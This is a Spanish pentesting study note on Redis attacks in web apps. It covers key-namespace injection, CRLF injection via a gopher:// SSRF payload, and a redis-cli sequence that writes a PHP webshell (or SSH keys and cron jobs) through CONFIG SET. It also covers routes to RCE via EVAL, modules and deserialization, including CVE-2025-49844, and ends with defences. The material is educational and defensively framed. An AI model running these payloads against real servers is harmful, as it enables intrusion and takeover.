---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Redis no tiene lenguaje de consulta: la inyección es de claves y de comandos CRLF, y en 2026 los hardenings por defecto han matado la mitad de las técnicas clásicas"
Fecha de actualización: 2026-12-17
Nota previa: "[[08 - NoSQLi en Mongoose y el stack Node]]"
Nota siguiente: "[[10 - Elasticsearch y OpenSearch]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

<mark style="background: #ADCCFFA6;">Redis es un almacén clave-valor en memoria sin lenguaje de consulta</mark>: no hay filtros, ni operadores, ni documentos. Por eso "NoSQL injection en Redis" significa algo completamente distinto a lo visto hasta aquí. Hay dos vectores a nivel de aplicación —**inyección de claves** e **inyección de comandos por CRLF**— y un tercero que es acceso directo al servicio.

En web, Redis casi nunca es la base de datos principal: es la caché, el almacén de sesiones, la cola de trabajos y el contador de *rate limiting*. Eso define qué se ataca.

# El protocolo RESP y por qué la inyección clásica es difícil

Redis habla **RESP** (*REdis Serialization Protocol*), un formato de texto donde cada comando es un array con la longitud declarada de cada elemento:

```text
*3\r\n$3\r\nSET\r\n$7\r\nsession\r\n$5\r\nvalue\r\n
```

<mark style="background: #FFB8EBA6;">Como cada argumento declara su longitud en bytes, un `\r\n` dentro de un valor **no** rompe el comando</mark>: el parser lee exactamente los bytes anunciados. Todos los clientes modernos (`redis-py`, `ioredis`, `node-redis`, `go-redis`, Lettuce) construyen RESP de esta forma, así que la inyección de comandos por concatenación —el equivalente del `'` de SQL— está cerrada por diseño.

La inyección de comandos aparece cuando algo **no** usa un cliente RESP: una petición HTTP mal dirigida al puerto 6379, un `EVAL` con Lua concatenado, o un cliente antiguo con modo "inline command".

# Vector 1: inyección de claves (el verdadero bug de aplicación)

El bug específico de Redis en una aplicación web. Las claves se organizan por convención con separadores, normalmente `:`:

```javascript
// Patrón omnipresente
await redis.set(`session:${sessionId}`, JSON.stringify(user));
await redis.get(`cache:user:${userId}:profile`);
await redis.incr(`ratelimit:${req.ip}:${endpoint}`);
```

<mark style="background: #FF5582A6;">Si el valor interpolado contiene el separador, el atacante escribe en un espacio de nombres que no le corresponde</mark>. Tres explotaciones concretas:

```text
# 1 · Colisión de caché → envenenamiento
userId = "123:profile"      →  cache:user:123:profile:profile   (benigno)
userId = "../admin"         →  Redis no normaliza rutas: la clave es literal (no explotable así)
userId = "1"  con campo     →  cache:user:1:profile  ← sobrescribe el perfil cacheado de otro

# 2 · Evasión de rate limiting
IP controlada vía X-Forwarded-For → cada petición incrementa una clave distinta → contador siempre a 1

# 3 · Secuestro de sesión por colisión de clave
sessionId elegido por el cliente → session:<id de la víctima>  → lees o sobrescribes su sesión
```

El caso 3 es el grave y conecta con [[18 - Gestión de sesión y cookies modernas|session fixation]]: si la aplicación acepta un identificador de sesión propuesto por el cliente y lo usa tal cual como clave de Redis, <mark style="background: #8000E1A6;">el atacante puede leer el valor de la sesión de otro usuario sin tocar Redis directamente</mark>, solo pidiendo el identificador adecuado.

Cómo probarlo: busca parámetros que acaben formando parte de una clave (IDs, nombres de caché, claves de *feature flag*, identificadores de tenant) y mete `:`, `*`, `?` y `[` — los tres últimos son comodines de `KEYS`/`SCAN` y, si la aplicación hace una búsqueda por patrón con tu entrada, un `*` te devuelve todo el espacio de claves.

# Vector 2: inyección de comandos por CRLF (vía SSRF)

El camino clásico y el que más impacto da. Redis acepta **comandos inline** separados por `\r\n`, así que cualquier primitiva que permita enviar bytes arbitrarios al puerto 6379 es ejecución de comandos Redis. La vía habitual es un [[02 - Identificación de SSRF|SSRF]] con el esquema `gopher://`, que sí permite construir el payload byte a byte:

```text
gopher://127.0.0.1:6379/_SET%20foo%20bar%0D%0AQUIT%0D%0A
```

El `_` tras la barra es el relleno que `gopher` descarta, y a partir de ahí cada `%0D%0A` cierra un comando. <mark style="background: #FFB86CA6;">Redis responde con errores a las líneas que no entiende (la cabecera HTTP, por ejemplo) pero **no cierra la conexión**</mark>, así que los comandos válidos que vayan detrás se ejecutan igual. Eso es lo que hace explotable incluso un SSRF que solo permita HTTP: las cabeceras generan errores, y un `Content-Type` o un parámetro con CRLF inyecta el comando.

# Vector 3: Redis accesible — y lo que ya no funciona en 2026

Si llegas al servicio (expuesto, o vía SSRF), lo primero es ver si hay autenticación:

```shell-session
$ redis-cli -h 10.0.0.5 INFO server
$ redis-cli -h 10.0.0.5 ACL WHOAMI        # Redis 6+: qué usuario soy
$ redis-cli -h 10.0.0.5 ACL LIST          # qué puede hacer cada usuario
$ redis-cli -h 10.0.0.5 CONFIG GET '*'    # configuración completa
$ redis-cli -h 10.0.0.5 --scan            # recorrer claves sin bloquear (nunca KEYS *)
```

`--scan` en vez de `KEYS *` no es un detalle de estilo: `KEYS *` es O(n) y **bloquea el servidor** mientras recorre todo el espacio de claves. En producción, con millones de claves, es un DoS.

## La técnica del webshell, y por qué está muerta por defecto

La escalada clásica a RCE era: redirigir el fichero de volcado RDB a la raíz web y guardar.

```shell-session
$ redis-cli -h victim CONFIG SET dir /var/www/html
$ redis-cli -h victim CONFIG SET dbfilename shell.php
$ redis-cli -h victim SET x '<?php system($_GET["c"]); ?>'
$ redis-cli -h victim SAVE
```

Las mismas tres líneas, cambiando `dir` por `/root/.ssh` y `dbfilename` por `authorized_keys`, escriben una clave SSH; apuntando a `/var/spool/cron/crontabs` escriben un cron.

> [!danger]+ 🔴 Redis 7+ bloquea esto por defecto — compruébalo antes de darlo por perdido
> Desde **Redis 7.0**, `dir` y `dbfilename` son <mark style="background: #FF5582A6;">configuraciones **inmutables**</mark>, y `MODULE LOAD` y `DEBUG` están **bloqueados**, salvo que el administrador los habilite explícitamente. El `redis.conf` que distribuye el proyecto lo deja así:
> ```text
> protected-mode yes
> # enable-protected-configs no    ← gobierna 'dir' y 'dbfilename'
> # enable-debug-command no
> # enable-module-command no
> ```
> Un `CONFIG SET dir` contra un Redis 7/8 por defecto devuelve `ERR CONFIG SET failed - can't set immutable config`. <mark style="background: #8000E1A6;">La técnica sigue viva en Redis ≤ 6.x y en despliegues donde alguien puso esos flags a `yes`</mark> (ocurre: algunos módulos y herramientas de backup lo exigen). Verifica con `CONFIG GET enable-protected-configs` antes de invertir tiempo. Fuente: [`redis.conf` de Redis 8.2](https://raw.githubusercontent.com/redis/redis/8.2/redis.conf).

Y `protected-mode yes` (por defecto) significa que **si el usuario `default` no tiene contraseña, Redis solo acepta conexiones locales**. Un Redis "abierto a internet sin contraseña" en 2026 implica que alguien desactivó protected-mode o configuró un `bind` explícito: es una mala configuración deliberada, no el estado por defecto.

## Lo que sí sigue funcionando

| Técnica | Requisito | Impacto |
| - | - | - |
| Lectura/escritura de sesiones y caché | Acceso al servicio | Secuestro de sesión, envenenamiento de caché |
| `SLAVEOF`/`REPLICAOF` a un *master* del atacante | `replicaof` permitido | El atacante controla el contenido completo de la base |
| `MODULE LOAD` de un `.so` propio | `enable-module-command yes` | RCE directo |
| `EVAL` con Lua | Permiso de `EVAL` en la ACL | Escape del sandbox de Lua → RCE |
| Deserialización del valor | La app deserializa lo cacheado | [[01 - Deserialización insegura - de dato a ejecución de código\|Deserialización insegura]] → RCE |

<mark style="background: #FF5582A6;">La última fila es la más rentable en un contexto web y la que casi nadie prueba</mark>: si la aplicación guarda objetos serializados en Redis (`pickle` en Python, `Marshal` en Ruby, `ObjectInputStream` en Java, `unserialize()` en PHP) y tú puedes escribir en una clave que luego se lee, el gadget de deserialización te da RCE **en el servidor de aplicación**, sin tocar el proceso de Redis.

## CVE-2025-49844 — "RediShell"

El fallo más grave del historial de Redis, y el que redefine el vector `EVAL`:

- **Qué es**: un *use-after-free* en el parser de Lua. Un script especialmente construido manipula el recolector de basura para que la liberación ocurra durante el parseo, lo que lleva a ejecución remota de código.
- **CVSS 9.9** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`), CWE-416.
- **Versiones afectadas**: el aviso dice literalmente `All` — *"the problem exists in all versions of Redis with Lua scripting"*. No publica rangos.
- **Versiones parcheadas**: exactamente cinco — `6.2.20`, `7.2.11`, `7.4.6`, `8.0.4`, `8.2.2`.
- **Requiere autenticación** (`PR:L`): necesitas poder ejecutar `EVAL`. El *workaround* oficial, sin parchear, es restringir `EVAL`/`EVALSHA` por ACL.

> [!warning]+ Dos cosas que se repiten sobre este CVE y no están en el aviso
> Circula mucho que el fallo llevaba **~13 años** en el código y que **Valkey** está igualmente afectado. Ninguna de las dos aparece en el aviso de Redis: la antigüedad viene de la divulgación de los investigadores que lo encontraron, y sobre Valkey el aviso <mark style="background: #FFB8EBA6;">no dice nada en absoluto</mark>. Que el *fork* comparta el intérprete de Lua lo hace plausible, pero <mark style="background: #FF5582A6;">si vas a afirmarlo en un informe, confírmalo contra el aviso del propio Valkey</mark>, no contra este.

<mark style="background: #FFB86CA6;">La implicación operativa: en un Redis donde ya tienes credenciales de bajo privilegio, un `EVAL` es RCE en el host</mark> si no está parcheado. Y un Redis con `requirepass` y un usuario sin restricciones de ACL cuenta como "autenticado". Fuente: [aviso GHSA-4789-qfc9-5f9q de Redis](https://github.com/redis/redis/security/advisories/GHSA-4789-qfc9-5f9q) (3 oct 2025).

# Defensa

| Medida | Qué cierra |
| - | - |
| **No construir claves con entrada cruda** — hashear o validar el identificador con allow-list | Vector 1 |
| `protected-mode yes` + `requirepass` fuerte + `bind` a loopback o red privada | Vector 3 |
| **ACL de Redis 6+** con un usuario por aplicación y comandos mínimos (`-@dangerous -eval -config -module`) | `EVAL`, `CONFIG`, `MODULE` |
| Dejar `enable-protected-configs`, `enable-debug-command` y `enable-module-command` en `no` | Webshell, módulos, debug |
| TLS para el tráfico de Redis | Interceptación, inyección en tránsito |
| No serializar objetos del lenguaje en Redis — usar JSON | La cadena de deserialización |
| Parchear a las versiones listadas arriba | CVE-2025-49844 |

> [!important]+ Dónde encaja Redis en un pentest web
> Redis rara vez es el objetivo: es el **pivote**. <mark style="background: #8000E1A6;">Se llega por SSRF y se sale con sesiones ajenas, caché envenenada o un gadget de deserialización</mark>. En bug bounty, el hallazgo reportable casi siempre es la inyección de claves (vector 1) o el SSRF que alcanza el puerto 6379 — no el `CONFIG SET dir`, que en una infraestructura moderna ya no funciona.

El siguiente motor sí tiene lenguaje de consulta, y uno muy expresivo: [[10 - Elasticsearch y OpenSearch]].

> [!info]+ Fuentes
> - [Redis — `redis.conf` 8.2 (protected-mode y configs protegidas)](https://raw.githubusercontent.com/redis/redis/8.2/redis.conf) · [Redis ACL](https://redis.io/docs/latest/operate/oss_and_stack/management/security/acl/) · [RESP protocol](https://redis.io/docs/latest/develop/reference/protocol-spec/)
> - [GHSA-4789-qfc9-5f9q — CVE-2025-49844 (RediShell)](https://github.com/redis/redis/security/advisories/GHSA-4789-qfc9-5f9q)
> - [HackTricks — 6379 Pentesting Redis](https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html) · [PayloadsAllTheThings — SSRF a Redis vía gopher](https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Request%20Forgery/)
